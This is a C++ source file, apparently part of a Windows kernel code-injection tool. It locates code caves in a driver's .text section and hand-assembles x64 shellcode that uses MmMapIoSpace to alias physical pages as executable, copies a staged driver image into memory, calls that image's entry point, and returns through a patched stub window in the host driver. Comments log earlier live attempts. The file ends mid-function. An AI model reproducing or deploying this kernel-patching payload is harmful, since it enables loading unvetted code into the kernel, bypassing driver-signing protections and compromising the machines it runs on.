#include "ExecPrime.h"
#include "Relocator.h"
#include "ImportAudit.h"

#include <algorithm>
#include <cstring>
#include <map>

#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#include <windows.h>

namespace dl
{
    namespace
    {
        inline constexpr size_t kNoRaw = size_t(-1);
        inline constexpr uint32_t kCaveNoiseFloor = 0x40;

        // ---- narrow FILE-layout image reader --------------------------------
        // Headers identity-mapped, then sections by their own
        // VirtualAddress/PointerToRawData — the same semantics as the
        // stage-[1]/[3]/[4] family, kept local so the LEDGER cannot drift
        // from the reader the plans use.
        struct Sec
        {
            uint32_t va = 0;
            uint32_t vSize = 0;
            uint32_t raw = 0;
            uint32_t rawSize = 0;
            char     name[8] = {};
        };

        size_t RvaToRaw(const std::vector<Sec>& secs, uint32_t sizeOfHeaders,
                        uint32_t rva, size_t length = 1)
        {
            if (rva < sizeOfHeaders)
                return length <= size_t(sizeOfHeaders - rva) ? size_t(rva)
                                                             : kNoRaw;
            for (const Sec& s : secs)
            {
                const uint64_t eff = s.vSize ? s.vSize : s.rawSize;
                if (rva >= s.va && uint64_t(rva) - s.va < eff)
                {
                    const uint64_t delta = uint64_t(rva) - s.va;
                    if (delta >= s.rawSize || length > s.rawSize - delta ||
                        length > eff - delta)
                        return kNoRaw;
                    return size_t(s.raw) + delta;
                }
            }
            return kNoRaw;
        }

        struct Img
        {
            uint32_t sizeOfHeaders = 0;
            std::vector<Sec> secs;
            IMAGE_NT_HEADERS64 nth{};

            bool Load(const std::vector<uint8_t>& bytes, std::string& diag)
            {
                const uint8_t* image = bytes.data();
                const size_t len = bytes.size();
                if (!image || len < sizeof(IMAGE_DOS_HEADER))
                {
                    diag = "img: file too small";
                    return false;
                }
                IMAGE_DOS_HEADER dos{};
                memcpy(&dos, image, sizeof(dos));
                if (dos.e_magic != IMAGE_DOS_SIGNATURE ||
                    dos.e_lfanew < LONG(sizeof(IMAGE_DOS_HEADER)))
                {
                    diag = "img: DOS magic/lfanew invalid";
                    return false;
                }
                const size_t ntOff = size_t(dos.e_lfanew);
                if (ntOff > len || sizeof(IMAGE_NT_HEADERS64) > len - ntOff)
                {
                    diag = "img: NT headers out of file";
                    return false;
                }
                memset(&nth, 0, sizeof(nth));
                memcpy(&nth, image + ntOff, sizeof(nth));
                if (nth.Signature != IMAGE_NT_SIGNATURE ||
                    nth.FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64 ||
                    nth.OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC)
                {
                    diag = "img: non-AMD64 PE";
                    return false;
                }
                sizeOfHeaders = nth.OptionalHeader.SizeOfHeaders;
                const uint16_t n = nth.FileHeader.NumberOfSections;
                const size_t tabOff =
                    ntOff + sizeof(uint32_t) + sizeof(IMAGE_FILE_HEADER) +
                    nth.FileHeader.SizeOfOptionalHeader;
                if (n == 0 || n > 96 ||
                    tabOff + size_t(n) * sizeof(IMAGE_SECTION_HEADER) > len)
                {
                    diag = "img: section table out of file";
                    return false;
                }
                secs.reserve(n);
                for (uint16_t i = 0; i < n; ++i)
                {
                    IMAGE_SECTION_HEADER sh{};
                    memcpy(&sh, image + tabOff + size_t(i) * sizeof(sh),
                           sizeof(sh));
                    Sec s{};
                    s.va = sh.VirtualAddress;
                    s.vSize = sh.Misc.VirtualSize;
                    s.raw = sh.PointerToRawData;
                    s.rawSize = sh.SizeOfRawData;
                    memcpy(s.name, sh.Name, sizeof(s.name));
                    const uint64_t extent = s.vSize ? s.vSize : s.rawSize;
                    if (uint64_t(s.raw) + s.rawSize > len ||
                        uint64_t(s.va) + extent > 0x08000000u)
                    {
                        diag = "img: section extents out of file";
                        return false;
                    }
                    secs.push_back(s);
                }
                return true;
            }

            size_t RawAt(uint32_t rva, size_t length = 1) const
            {
                return RvaToRaw(secs, sizeOfHeaders, rva, length);
            }
        };

        bool IsTextSec(const Sec& s) { return memcmp(s.name, ".text", 5) == 0; }
        bool IsPdataSec(const Sec& s) { return memcmp(s.name, ".pdata", 6) == 0; }

        // ---- payload assembler (byte-pinned via ml64 ground truth) ---------
        // Every opcode stream was assembled with ml64 + dumpbin /disasm this
        // session (Temp\opencode payload_check.asm / abs_test2.asm); shapes
        // are pinned, relaces/immediates are the emitter's math. NO
        // rip-relative anywhere: every runtime-unknown value is a patched
        // immediate.
        struct Asm
        {
            std::vector<uint8_t> b;
            std::map<std::string, size_t> labels;

            struct RelFix { size_t at = 0; const char* label = nullptr; };
            std::vector<RelFix> relFixes;
            struct ImmFix { size_t at = 0; const char* label = nullptr; };
            std::vector<ImmFix> immFixes;

            void Label(const char* name) { labels[name] = b.size(); }

            void Push(std::initializer_list<uint8_t> v)
            {
                for (uint8_t x : v)
                    b.push_back(x);
            }

            void Im32(uint32_t x)
            {
                for (int i = 0; i < 4; ++i)
                    b.push_back(uint8_t((x >> (8 * i)) & 0xFF));
            }

            void Im64(uint64_t x)
            {
                for (int i = 0; i < 8; ++i)
                    b.push_back(uint8_t((x >> (8 * i)) & 0xFF));
            }

            void Im64At(size_t at, uint64_t x)
            {
                for (int i = 0; i < 8; ++i)
                    b[at + i] = uint8_t((x >> (8 * i)) & 0xFF);
            }

            // rel field of E8/E9 sits at S+1 with pc = S+5; of 0F8x at S+2
            // with pc = S+6. Both give pc = cave + fieldAt + 4, so the
            // internal rel = label - (fieldAt + 4) (caveVa cancels).
            void FixRel32(const char* label)
            {
                relFixes.push_back({b.size(), label});
                Im32(0);
            }

            void FixImm64(const char* label)
            {
                immFixes.push_back({b.size(), label});
                Im64(0);
            }
        };

        // EXTERNAL rel32 (E8/E9): target VA known at assembly time; call
        // AFTER pushing the opcode byte so b.size() is the field position.
        void ExternalRel32(Asm& a, uint64_t targetVa, uint64_t selfVa)
        {
            const uint64_t pc = selfVa + a.b.size() + 4;
            const int64_t r = int64_t(targetVa) - int64_t(pc);
            for (int i = 0; i < 4; ++i)
                a.b.push_back(uint8_t((uint64_t(r) >> (8 * i)) & 0xFF));
        }

        bool AssemblePayload(const PayloadParams& p, uint64_t caveVa,
                             std::vector<uint8_t>& out, uint32_t& codeBytes,
                             std::string& diag)
        {
            out.clear();
            Asm a;
            auto& b = a.b;
            const auto push = [&](std::initializer_list<uint8_t> v) { a.Push(v); };
            const auto im32 = [&](uint32_t v) { a.Im32(v); };
            const auto rel = [&](const char* l) { a.FixRel32(l); };

            const uint64_t moduleBase = p.stubVa - kWindowStubRva;
            const uint64_t memcpyVa = moduleBase + kWindowCopyRva;
            const uint64_t tailVa = moduleBase + kWindowTailRva;

            // SIZE CONTRACT: the extent fit is enforced at plan time
            // (caveRvaEff + stream <= host extent, page-edge guard); this
            // emitter's stream must stay comfortably inside the smallest
            // policy host the ledger offers. The PFN table lives in the
            // SCRATCH PAGE (payload reads u64 entries at scratch+0x10),
            // the fail paths share ONE loud tag, and the mode split reuses
            // the natural fall-through - every byte here is deliberate.

            // ---- prologue: 6 nonvolatile pushes keep rsp 16-aligned -----
            // (r15 = rsp home, r14 = loop counter, r13 = PFN-table cursor,
            //  r12 = dst cursor, rbp = mode; ALL loop state lives in
            //  NONVOLATILE registers - r9/r10/r11 are caller-saved and the
            //  first live fire proved the callees clobber them.)
            push({0x41, 0x57});                                  // push r15
            push({0x41, 0x56});                                  // push r14
            push({0x41, 0x55});                                  // push r13
            push({0x41, 0x54});                                  // push r12
            push({0x55});                                        // push rbp
            push({0x56});                                        // push rsi
            push({0x4C, 0x8B, 0xFC});                            // mov r15,rsp
            push({0x48, 0x81, 0xEC, 0x80, 0x00, 0x00, 0x00});    // sub rsp,0x80

            // ---- open the scratch window; read the mode byte ------------
            // scratchPa is u64 wire: movabs rcx,imm64 (MmMapIoSpace takes
            // the full 64-bit PHYSICAL_ADDRESS in rcx).
            push({0x48, 0xB9});      a.Im64(p.scratchPa);        // movabs rcx,PA
            push({0xBA, 0x00, 0x10, 0x00, 0x00});                // mov edx,0x1000
            push({0x45, 0x33, 0xC0});                            // xor r8d,r8d
            push({0x48, 0xB8});      a.Im64(p.mapFn);            // mov rax,MAPFN
            push({0xFF, 0xD0});                                  // call rax
            push({0x48, 0x85, 0xC0});                            // test rax,rax
            push({0x0F, 0x84});      rel("fail");                // jz fail
            push({0x48, 0x89, 0x44, 0x24, 0x58});                // [rsp+58],rax
            push({0x80, 0x38, 0x00});                            // cmp byte [rax],0
            push({0x0F, 0x85});      rel("haveA");               // jnz haveA (1)

            // mode 0: allocate the contig landing zone (MmCached=1: the
            // exec alias below shares these physical pages - one coherent
            // WB view pair), then EXEC-ALIAS the same range via
            // MmGetPhysicalAddress + MmMapIoSpace (the alloc's own mapping
            // is NX data - fire #5: the entry fetch at A+0x1730 faulted
            // NX; IoSpace aliases execute)
            push({0x33, 0xED});                                  // xor ebp,ebp
            push({0xB9});            im32(p.lenBytes);           // mov ecx,LEN
            push({0x33, 0xD2});                                  // xor edx,edx
            // HighestAcceptableAddress = full 48-bit PA space (movabs
            // r8,imm64). The old mov r8d,-1 capped the contig alloc at
            // 4GB-1 - fine on a fresh boot, fatal once the low pool
            // drains (dry-pool boots: the alloc fails, fire1 reports
            // base 0 with status 0). The whole payload is already u64
            // wire (qword PFN table, movabs PA args), so a high draw is
            // handled everywhere downstream.
            push({0x49, 0xB8});      a.Im64(0x0000FFFFFFFFFFFFull); // movabs r8,MAXPA
            push({0x45, 0x33, 0xC9});                            // xor r9d,r9d
            push({0x6A, 0x01});                                  // push 1
            push({0x58});                                        // pop rax
            push({0x89, 0x44, 0x24, 0x20});                      // [rsp+0x20]=1
            push({0x48, 0xB8});      a.Im64(p.specifyFn);        // mov rax,SPECIFY
            push({0xFF, 0xD0});                                  // call rax
            push({0x48, 0x85, 0xC0});                            // test rax,rax
            push({0x0F, 0x84});      rel("fail");                // jz fail
            push({0x48, 0x8B, 0xC8});                            // rcx,rax (A)
            push({0x48, 0xB8});      a.Im64(p.getPhysFn);        // mov rax,GETPHYS
            push({0xFF, 0xD0});                                  // call rax
            push({0x48, 0x85, 0xC0});                            // test rax,rax
            push({0x0F, 0x84});      rel("fail");                // jz fail
            push({0x48, 0x8B, 0xC8});                            // rcx,rax (PA)
            push({0xBA});            im32(p.lenBytes);           // mov edx,LEN
            push({0x6A, 0x01});                                  // push 1
            push({0x41, 0x58});                                  // pop r8d
            push({0x48, 0xB8});      a.Im64(p.mapFn);            // mov rax,MAPFN
            push({0xFF, 0xD0});                                  // call rax
            push({0x48, 0x85, 0xC0});                            // test rax,rax
            push({0x0F, 0x84});      rel("fail");                // jz fail
            push({0x48, 0x89, 0x44, 0x24, 0x50});                // [rsp+50]=X
            push({0xE9});            rel("mirror");              // jmp mirror

            a.Label("haveA");
            push({0xBD, 0x01, 0x00, 0x00, 0x00});                // mov ebp,1 (mode)
            push({0x48, 0x8B, 0x44, 0x24, 0x58});                // rax=[rsp+58]
            push({0x48, 0x8B, 0x40, 0x08});                      // rax=[rax+8]
            push({0x48, 0x85, 0xC0});                            // test rax,rax
            push({0x0F, 0x84});      rel("fail");                // jz fail
            push({0x48, 0x89, 0x44, 0x24, 0x50});                // [rsp+50],rax
                                                                 // fall through
            a.Label("mirror");
            // CALLEE-PROOF STATE (fire #3 lesson: a callee inside the loop
            // did not preserve a nonvolatile counter - the loop ran away
            // 275 pages past A). Table cursor @+0x68, dst byte offset
            // @+0x70, counter @+0x78: ALL frame-resident, reloaded every
            // iteration; no register survives a call.
            push({0x48, 0x8B, 0x44, 0x24, 0x58});                // rax=[rsp+58]
            push({0x48, 0x83, 0xC0, 0x10});                      // rax,+0x10
            push({0x48, 0x89, 0x44, 0x24, 0x68});                // [rsp+68]=tbl
            push({0xC7, 0x44, 0x24, 0x78}); im32(p.pageCount);   // [rsp+78]=cnt
            push({0x33, 0xC0});                                  // xor eax,eax
            push({0x48, 0x89, 0x44, 0x24, 0x70});                // [rsp+70]=0
            a.Label("mirrorTop");
            push({0x48, 0x8B, 0x44, 0x24, 0x68});                // rax=[rsp+68]
            push({0x48, 0x8B, 0x08});                            // rcx,[rax] (u64 PA)
            push({0xBA, 0x00, 0x10, 0x00, 0x00});                // edx,0x1000
            push({0x45, 0x33, 0xC0});                            // xor r8d,r8d
            push({0x48, 0xB8});      a.Im64(p.mapFn);            // mov rax,MAPFN
            push({0xFF, 0xD0});                                  // call rax
            push({0x48, 0x85, 0xC0});                            // test rax,rax
            push({0x0F, 0x84});      rel("fail");                // jz fail
            push({0x48, 0x89, 0x44, 0x24, 0x60});                // [rsp+60],rax
            push({0x48, 0x8B, 0xD0});                            // rdx,rax (src)
            push({0x48, 0x8B, 0x4C, 0x24, 0x70});                // rcx=[rsp+70]
            push({0x48, 0x03, 0x4C, 0x24, 0x50});                // rcx+=A
            push({0x41, 0xB8, 0x00, 0x10, 0x00, 0x00});          // r8d,0x1000
            push({0xE8});  ExternalRel32(a, memcpyVa, caveVa);   // call memcpy
            push({0x48, 0x8B, 0x4C, 0x24, 0x60});                // rcx=[rsp+60]
            push({0xBA, 0x00, 0x10, 0x00, 0x00});                // edx,0x1000
            push({0x48, 0xB8});      a.Im64(p.unmapFn);          // rax,UNMAPFN
            push({0xFF, 0xD0});                                  // call rax
            push({0x48, 0x83, 0x44, 0x24, 0x68, 0x08});          // add [68],8 (qword stride)
            push({0x48, 0x81, 0x44, 0x24, 0x70,
                  0x00, 0x10, 0x00, 0x00});                      // add [70],0x1000
            push({0xFF, 0x4C, 0x24, 0x78});                      // dec [rsp+78]
            push({0x0F, 0x85});      rel("mirrorTop");           // jnz loop
                                                                 // stage split
            push({0x85, 0xED});                                  // test ebp,ebp
            push({0x0F, 0x85});      rel("fire2");               // jnz fire2
            // fire1: scratch +0x08 = A; status echo 0
            push({0x48, 0x8B, 0x4C, 0x24, 0x50});                // rcx=[rsp+50]
            push({0x48, 0x8B, 0x44, 0x24, 0x58});                // rax=[rsp+58]
            push({0x48, 0x89, 0x48, 0x08});                      // [rax+8],rcx
            push({0x31, 0xDB});                                  // xor ebx,ebx
            push({0xE9});            rel("tail");                // jmp tail

            a.Label("fire2");
            // callee-proof: reload A from the frame for every operand
            // (the entry call itself is an unknown-ABI callee)
            push({0x48, 0x8B, 0x44, 0x24, 0x50});                // rax=A
            push({0x48, 0x8D, 0x80}); im32(p.entryRva);          // lea rax,[rax+ENTRY]
            push({0x48, 0x8B, 0x4C, 0x24, 0x50});                // rcx=A
            push({0x48, 0x8D, 0x89}); im32(p.drObjRva);          // lea rcx,[rcx+DROBJ]
            push({0x48, 0x8B, 0x54, 0x24, 0x50});                // rdx=A
            push({0x48, 0x8D, 0x92}); im32(p.regPathUStrRva);    // lea rdx,[rdx+REGU]
            push({0xFF, 0xD0});                                  // call rax
            push({0x8B, 0xD8});                                  // mov ebx,eax
            push({0x80, 0x7C, 0x24, 0x40,
                  uint8_t(p.freeAfterEntry ? 1 : 0)});           // cmp [rsp+40]
            push({0x0F, 0x84});      rel("tail");                // jz tail (keep)
            push({0x48, 0x8B, 0x4C, 0x24, 0x50});                // rcx=A
            push({0x48, 0xB8});      a.Im64(p.freeFn);           // rax,FREEFN
            push({0xFF, 0xD0});                                  // call rax
            push({0xE9});            rel("tail");                // jmp tail

            a.Label("fail");
            push({0xBB, 0x70, 0x01, 0x00, 0xC0});                // mov ebx,0xC0000170
            a.Label("tail");
            push({0x49, 0x8B, 0xE7});                            // mov rsp,r15
            push({0x5E});                                        // pop rsi
            push({0x5D});                                        // pop rbp
            push({0x41, 0x5C});                                  // pop r12
            push({0x41, 0x5D});                                  // pop r13
            push({0x41, 0x5E});                                  // pop r14
            push({0x41, 0x5F});                                  // pop r15
            push({0xE9});  ExternalRel32(a, tailVa, caveVa);     // jmp tail

            // ---- resolve internal fixups ----------------------------------
            for (const Asm::RelFix& f : a.relFixes)
            {
                const auto it = a.labels.find(f.label);
                if (it == a.labels.end())
                {
                    diag = std::string("payload: unbound label ") + f.label;
                    return false;
                }
                const int64_t r = int64_t(it->second) - int64_t(f.at + 4);
                for (int i = 0; i < 4; ++i)
                    b[f.at + i] = uint8_t((uint64_t(r) >> (8 * i)) & 0xFF);
            }

            codeBytes = uint32_t(b.size());
            out.swap(a.b);

            diag.clear();
            return true;
        }
    } // namespace

    // ---- LoadLedger ---------------------------------------------------------
    bool ExecPrime::LoadLedger(const std::vector<uint8_t>& fileBytes,
                               CaveLedger& out, std::string& diag)
    {
        out = CaveLedger{};
        Img img;
        if (!img.Load(fileBytes, diag))
            return false;

        const Sec* text = nullptr;
        const Sec* pdata = nullptr;
        for (const Sec& s : img.secs)
        {
            if (IsTextSec(s) && !text)
                text = &s;
            if (IsPdataSec(s) && !pdata)
                pdata = &s;
        }
        if (!text)
        {
            diag = "ledger: no .text section";
            return false;
        }
        out.textRva = text->va;
        const uint32_t textExtent = text->vSize ? text->vSize : text->rawSize;
        out.textSize = textExtent;

        // .text must be file-resident end to end (candidate bytes are read):
        if (textExtent == 0 || text->rawSize < textExtent)
        {
            diag = "ledger: .text not fully file-resident";
            return false;
        }
        const size_t textRaw = text->raw;
        const uint8_t* tb = fileBytes.data() + textRaw;

        // RUNTIME_FUNCTION extents (the .pdata function coverage). The
        // EXCEPTION data directory is the ground truth (SizeOfRawData is
        // file-padded and not entry-aligned on the real ioManager.sys);
        // the .pdata section extents are the fallback when the directory
        // is absent (the offline fixture shape).
        struct Range { uint32_t begin, end; };
        std::vector<Range> fns;
        if (pdata)
        {
            size_t fnRaw = kNoRaw;
            size_t fnBytes = 0;
            const IMAGE_DATA_DIRECTORY ex =
                img.nth.OptionalHeader.NumberOfRvaAndSizes >
                        IMAGE_DIRECTORY_ENTRY_EXCEPTION
                    ? img.nth.OptionalHeader
                          .DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION]
                    : IMAGE_DATA_DIRECTORY{};
            if (ex.Size != 0 && ex.VirtualAddress != 0)
            {
                if (ex.Size % 12 != 0)
                {
                    diag = "ledger: exception directory size unaligned";
                    return false;
                }
                fnRaw = img.RawAt(ex.VirtualAddress, ex.Size);
                if (fnRaw == kNoRaw || fnRaw + ex.Size > fileBytes.size())
                {
                    diag = "ledger: exception directory not resident";
                    return false;
                }
                fnBytes = ex.Size;
            }
            else
            {
                // section fallback: the entry-accurate extent is the
                // VirtualSize rounded DOWN to a 12-byte multiple.
                fnRaw = pdata->raw;
                const uint64_t eff = pdata->vSize ? pdata->vSize : pdata->rawSize;
                fnBytes = size_t(std::min<uint64_t>(eff, pdata->rawSize) / 12) * 12;
            }
            if (fnRaw == kNoRaw || fnBytes == 0)
            {
                diag = "ledger: no runtime functions to walk";
                return false;
            }
            const size_t count = fnBytes / 12;
            for (size_t i = 0; i < count; ++i)
            {
                uint32_t begin = 0, end = 0;
                memcpy(&begin, fileBytes.data() + fnRaw + i * 12, 4);
                memcpy(&end, fileBytes.data() + fnRaw + i * 12 + 4, 4);
                if (end <= begin)
                {
                    diag = "ledger: runtime function extent inverted";
                    return false;
                }
                // RUNTIME_FUNCTIONs cover EVERY code section (PAGE/INIT on
                // the real ioManager.sys); only the .text extents gate the
                // cave hunt - anything outside .text is skipped, not a
                // refusal.
                if (begin < text->va || end > text->va + textExtent)
                    continue;
                fns.push_back({begin, end});
                ++out.functionCount;
            }
            if (fns.empty())
            {
                diag = "ledger: no .text runtime functions to walk";
                return false;
            }
        }

        // relocation-entry audit: any non-ABSOLUTE directive landing inside
        // .text vetoes the whole ledger loudly (loaded bytes would rotate
        // away from the file bytes the restore plan clones).
        {
            const IMAGE_DATA_DIRECTORY d =
                img.nth.OptionalHeader.NumberOfRvaAndSizes >
                        IMAGE_DIRECTORY_ENTRY_BASERELOC
                    ? img.nth.OptionalHeader
                          .DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC]
                    : IMAGE_DATA_DIRECTORY{};
            if (d.Size != 0 && d.VirtualAddress != 0)
            {
                const size_t dirRaw = img.RawAt(d.VirtualAddress, d.Size);
                if (dirRaw == kNoRaw || dirRaw + d.Size > fileBytes.size())
                {
                    diag = "ledger: reloc directory not resident";
                    return false;
                }
                size_t off = dirRaw;
                const size_t dirEnd = dirRaw + d.Size;
                size_t guard = 0;
                while (guard++ < 8192 &&
                       off + sizeof(IMAGE_BASE_RELOCATION) <= dirEnd)
                {
                    IMAGE_BASE_RELOCATION blk{};
                    memcpy(&blk, fileBytes.data() + off, sizeof(blk));
                    if (blk.SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION) ||
                        (blk.SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) %
                                sizeof(uint16_t) != 0 ||
                        off + blk.SizeOfBlock > dirEnd)
                    {
                        diag = "ledger: malformed reloc block";
                        return false;
                    }
                    const uint32_t cnt =
                        (blk.SizeOfBlock - uint32_t(sizeof(IMAGE_BASE_RELOCATION))) /
                        uint32_t(sizeof(uint16_t));
                    for (uint32_t i = 0; i < cnt; ++i)
                    {
                        uint16_t e = 0;
                        memcpy(&e, fileBytes.data() + off +
                                       sizeof(IMAGE_BASE_RELOCATION) +
                                       size_t(i) * sizeof(e), sizeof(e));
                        if (uint16_t(e >> 12) == IMAGE_REL_BASED_ABSOLUTE)
                            continue;
                        const uint64_t target =
                            uint64_t(blk.VirtualAddress) + (e & 0xFFFu);
                        if (target >= text->va &&
                            target < uint64_t(text->va) + textExtent)
                            ++out.relocationVeto;
                    }
                    off += blk.SizeOfBlock;
                }
                if (out.relocationVeto != 0)
                {
                    diag = "ledger: reloc directives land in .text "
                           "(caves vetoed)";
                    return false;
                }
            }
        }

        // ---- uncovered intervals, cut to single-page candidates ----------
        // AND host extents (function bodies) collected for the audits ----
        {
            std::sort(fns.begin(), fns.end(),
                      [](const Range& x, const Range& y)
                      { return x.begin < y.begin; });
            auto emitGap = [&](uint32_t gapB, uint32_t gapE)
            {
                uint32_t rva = gapB;
                while (rva < gapE)
                {
                    const uint32_t pageStart = rva & ~uint32_t(0xFFF);
                    const uint32_t pageEnd = pageStart + 0x1000;
                    const uint32_t cutB = (pageStart >= gapB) ? pageStart : gapB;
                    const uint32_t cutE = (pageEnd < gapE) ? pageEnd : gapE;
                    if (cutE > cutB && cutE - cutB >= kCaveNoiseFloor)
                    {
                        CaveLedger::Cave c{};
                        c.rva = cutB;
                        c.byteCount = cutE - cutB;
                        bool all163 = true;
                        for (uint32_t i = 0; i < c.byteCount; ++i)
                        {
                            if (tb[cutB - text->va + i] != 0xCC)
                            {
                                all163 = false;
                                break;
                            }
                        }
                        c.int3Run = all163;
                        out.caves.push_back(c);
                    }
                    rva = pageEnd;
                }
            };
            uint32_t cursor = text->va;
            for (const Range& f : fns)
            {
                if (f.begin > cursor)
                    emitGap(cursor, f.begin);
                if (f.end > cursor)
                    cursor = f.end;
            }
            if (cursor < text->va + textExtent)
                emitGap(cursor, text->va + textExtent);

            for (const Range& f : fns)
            {
                CaveLedger::Host h{};
                h.begin = f.begin;
                h.end = f.end;
                h.clean = true;
                out.hosts.push_back(h);
            }
        }

        // ---- shared audit passes -----------------------------------------
        // 1) every branch target in .text (rel32 + rel8 families);
        // 2) every relocated VALUE read as an RVA (jump-table/data refs).
        {
            const uint32_t scanB = text->va;
            const uint32_t scanE = text->va + textExtent;
            std::vector<std::pair<uint64_t, uint64_t>> targets; // (source, target)
            for (uint32_t r = scanB; r + 8 <= scanE; ++r)
            {
                const size_t k = r - scanB;
                const uint8_t byte = tb[k];
                if (byte == 0xE8 || byte == 0xE9)
                {
                    int32_t rel = 0;
                    memcpy(&rel, tb + k + 1, 4);
                    targets.push_back({uint64_t(r), uint64_t(r) + 5 + int64_t(rel)});
                }
                else if (byte == 0x0F && tb[k + 1] >= 0x80 &&
                         tb[k + 1] <= 0x8F)
                {
                    int32_t rel = 0;
                    memcpy(&rel, tb + k + 2, 4);
                    targets.push_back({uint64_t(r), uint64_t(r) + 6 + int64_t(rel)});
                }
                else if ((byte >= 0x70 && byte <= 0x7F) || byte == 0xEB)
                {
                    const int8_t rel = int8_t(tb[k + 1]);
                    targets.push_back({uint64_t(r), uint64_t(r) + 2 + rel});
                }
            }
            // relocated values as RVAs (value - ImageBase):
            std::vector<uint64_t> relocVals;
            {
                const IMAGE_DATA_DIRECTORY d =
                    img.nth.OptionalHeader.NumberOfRvaAndSizes >
                            IMAGE_DIRECTORY_ENTRY_BASERELOC
                        ? img.nth.OptionalHeader
                              .DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC]
                        : IMAGE_DATA_DIRECTORY{};
                if (d.Size != 0 && d.VirtualAddress != 0)
                {
                    const size_t dirRaw = img.RawAt(d.VirtualAddress, d.Size);
                    if (dirRaw != kNoRaw && dirRaw + d.Size <= fileBytes.size())
                    {
                        size_t off = dirRaw;
                        const size_t dirEnd = dirRaw + d.Size;
                        size_t guard = 0;
                        while (guard++ < 8192 &&
                               off + sizeof(IMAGE_BASE_RELOCATION) <= dirEnd)
                        {
                            IMAGE_BASE_RELOCATION blk{};
                            memcpy(&blk, fileBytes.data() + off, sizeof(blk));
                            if (blk.SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION) ||
                                (blk.SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) %
                                        sizeof(uint16_t) != 0 ||
                                off + blk.SizeOfBlock > dirEnd)
                                break;
                            const uint32_t cnt =
                                (blk.SizeOfBlock -
                                 uint32_t(sizeof(IMAGE_BASE_RELOCATION))) /
                                uint32_t(sizeof(uint16_t));
                            for (uint32_t i = 0; i < cnt; ++i)
                            {
                                uint16_t e = 0;
                                memcpy(&e,
                                       fileBytes.data() + off +
                                           sizeof(IMAGE_BASE_RELOCATION) +
                                           size_t(i) * sizeof(e),
                                       sizeof(e));
                                const uint16_t type = uint16_t(e >> 12);
                                if (type == IMAGE_REL_BASED_ABSOLUTE)
                                    continue;
                                const uint32_t rva =
                                    blk.VirtualAddress + (e & 0xFFFu);
                                const size_t len =
                                    type == IMAGE_REL_BASED_DIR64 ? 8 : 4;
                                const size_t raw = img.RawAt(rva, len);
                                if (raw == kNoRaw || raw + len > fileBytes.size())
                                    continue;
                                uint64_t v = 0;
                                memcpy(&v, fileBytes.data() + raw, len);
                                relocVals.push_back(
                                    v - img.nth.OptionalHeader.ImageBase);
                            }
                            off += blk.SizeOfBlock;
                        }
                    }
                }
            }

            const auto landsInside = [&](uint64_t t, uint64_t b, uint64_t e)
            { return t >= b && t < e; };

            // gap caves: ANY landing vetoes (a gap holds no code of its own)
            for (CaveLedger::Cave& c : out.caves)
            {
                for (const auto& st : targets)
                {
                    if (landsInside(st.second, c.rva, c.rva + c.byteCount))
                    {
                        c.byteCount = 0;
                        break;
                    }
                }
            }
            // hosts: a FOREIGN branch landing strictly inside (branches from
            // the host's own body are its internal flow) or a relocated
            // value pointing inside vetoes cleanliness; the foreign sources
            // are recorded for the transitive-deadness policy check
            for (CaveLedger::Host& h : out.hosts)
            {
                for (const auto& st : targets)
                {
                    if (st.first >= h.begin && st.first < h.end)
                        continue; // internal flow
                    if (landsInside(st.second, uint64_t(h.begin) + 1, h.end))
                    {
                        if (h.foreignCount < CaveLedger::Host::kMaxForeignXrefs)
                            h.foreign[h.foreignCount++] = uint32_t(st.first);
                        else
                            h.foreignOverflow = true;
                        h.clean = false;
                    }
                }
                if (h.clean)
                {
                    for (uint64_t v : relocVals)
                    {
                        if (landsInside(v, h.begin, h.end))
                        {
                            h.clean = false;
                            h.relocDirty = true;
                            break;
                        }
                    }
                }
            }

            std::vector<CaveLedger::Cave> cleanCaves;
            for (const CaveLedger::Cave& c : out.caves)
                if (c.byteCount > 0)
                    cleanCaves.push_back(c);
            out.caves.swap(cleanCaves);
        }

        diag.clear();
        return true;
    }

    // ---- PlanStage1 ---------------------------------------------------------
    bool ExecPrime::PlanStage1(const std::vector<uint8_t>& fileBytes,
                               const CaveLedger& ledger,
                               uint64_t stubVa, uint32_t stubPagePfn,
                               uint32_t cavePagePfn,
                               const uint32_t* allowedHosts,
                               size_t allowedHostCount,
                               const PayloadParams& payload,
                               Stage1Plan& out, std::string& diag,
                               bool allowHighPfn)
    {
        out = Stage1Plan{};
        if (fileBytes.size() < 0x400 || fileBytes.size() > 0x08000000u)
        {
            diag = "stage1: file bytes out of planned range";
            return false;
        }
        if (stubVa == 0 || (stubVa & 0xFFFF800000000000ull) != 0xFFFF800000000000ull)
        {
            diag = "stage1: stubVa not a canonical kernel VA";
            return false;
        }
        if ((stubVa & 0xFFF) != (kWindowStubRva & 0xFFF))
        {
            diag = "stage1: stubVa low bits mismatch the 0x134C window offset";
            return false;
        }
        if (!allowHighPfn &&
            (stubPagePfn > kMaxStagingPfn || cavePagePfn > kMaxStagingPfn))
        {
            diag = "stage1: patch page PFN above the <4GB u32 PA ceiling";
            return false;
        }
        if (payload.scratchPa == 0)
        {
            diag = "stage1: scratch PA unset";
            return false;
        }
        // scratch-table capacity: the table lives at scratch+0x10, u64 per
        // page, one 4KB page -> 508 entries max.
        if (payload.pageCount > (kStagingPage - 0x10) / 8)
        {
            diag = "stage1: pageCount exceeds the scratch PFN-table capacity";
            return false;
        }
        for (size_t i = 0; i < payload.stagedCount; ++i)
        {
            if (payload.stagedPa[i] == 0)
            {
                diag = "stage1: staged PA unset";
                return false;
            }
        }
        if (payload.pageCount == 0 ||
            payload.pageCount * 0x1000 != payload.lenBytes ||
            payload.stagedCount != payload.pageCount)
        {
            diag = "stage1: payload page math inconsistent";
            return false;
        }

        Img img;
        if (!img.Load(fileBytes, diag))
            return false;

        // ---- window pattern gate: file bytes == the pinned 9 bytes -------
        {
            const size_t raw = img.RawAt(kWindowStubRva, kWindowBytes);
            if (raw == kNoRaw || raw + kWindowBytes > fileBytes.size())
            {
                diag = "stage1: 0x134C window not file-resident";
                return false;
            }
            if (memcmp(fileBytes.data() + raw, kWindowOriginal.data(),
